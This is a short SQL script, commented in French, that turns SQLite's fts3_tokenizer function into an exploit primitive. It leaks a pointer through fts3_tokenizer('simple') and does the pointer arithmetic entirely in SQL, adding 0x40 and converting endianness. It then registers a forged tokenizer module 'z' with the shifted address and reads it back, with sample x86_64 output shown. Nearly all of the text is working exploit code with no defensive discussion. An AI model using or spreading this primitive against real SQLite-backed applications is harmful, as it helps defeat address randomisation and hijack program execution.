-- Arithmetique de pointeur entierement en SQL sur le leak fts3_tokenizer.
-- hex(fts3_tokenizer('simple')) est en little-endian (8 octets).
-- 1re requete : orig, valeur + 0x40 en big-endian, valeur + 0x40 en little-endian.
-- 2e requete  : calcule + 0x40 dans une sous-requete scalaire (WITH ...),
--               unhex -> blob, enregistre le module 'z' et le relit.
-- Sortie attendue (exemple x86_64) :
--   C0A0EC1919580000|0000581919ECA100|00A1EC1919580000   (orig | +64 BE | +64 LE)
--   <pointeur+0x40>|<pointeur+0x40>
WITH RECURSIVE
 p(h) AS (SELECT hex(fts3_tokenizer('simple'))),
 n1(k,n) AS (SELECT 8,0 UNION ALL
             SELECT k-1, n*256
                    + (instr('0123456789ABCDEF', substr(p.h,2*k-1,1))-1)*16
                    + (instr('0123456789ABCDEF', substr(p.h,2*k,1))-1)
             FROM n1, p WHERE k>=1),
 val(n) AS (SELECT n+64 FROM n1 WHERE k=0),
 le(k, n, s) AS (SELECT 1, n, '' FROM val UNION ALL
                 SELECT k+1, n/256, s || printf('%02X', n%256) FROM le WHERE k<=8)
SELECT (SELECT h FROM p) AS orig,
       (SELECT printf('%016X',n) FROM val) AS new_be,
       (SELECT s FROM le WHERE k=9) AS new_le;

SELECT hex(fts3_tokenizer('z', unhex((WITH RECURSIVE
 p(h) AS (SELECT hex(fts3_tokenizer('simple'))),
 n1(k,n) AS (SELECT 8,0 UNION ALL
             SELECT k-1, n*256
                    + (instr('0123456789ABCDEF', substr(p.h,2*k-1,1))-1)*16
                    + (instr('0123456789ABCDEF', substr(p.h,2*k,1))-1)
             FROM n1, p WHERE k>=1),
 val(n) AS (SELECT n+64 FROM n1 WHERE k=0),
 le(k, n, s) AS (SELECT 1, n, '' FROM val UNION ALL
                 SELECT k+1, n/256, s || printf('%02X', n%256) FROM le WHERE k<=8)
 SELECT s FROM le WHERE k=9)))) AS reg_z,
 hex(fts3_tokenizer('z')) AS z_rb;
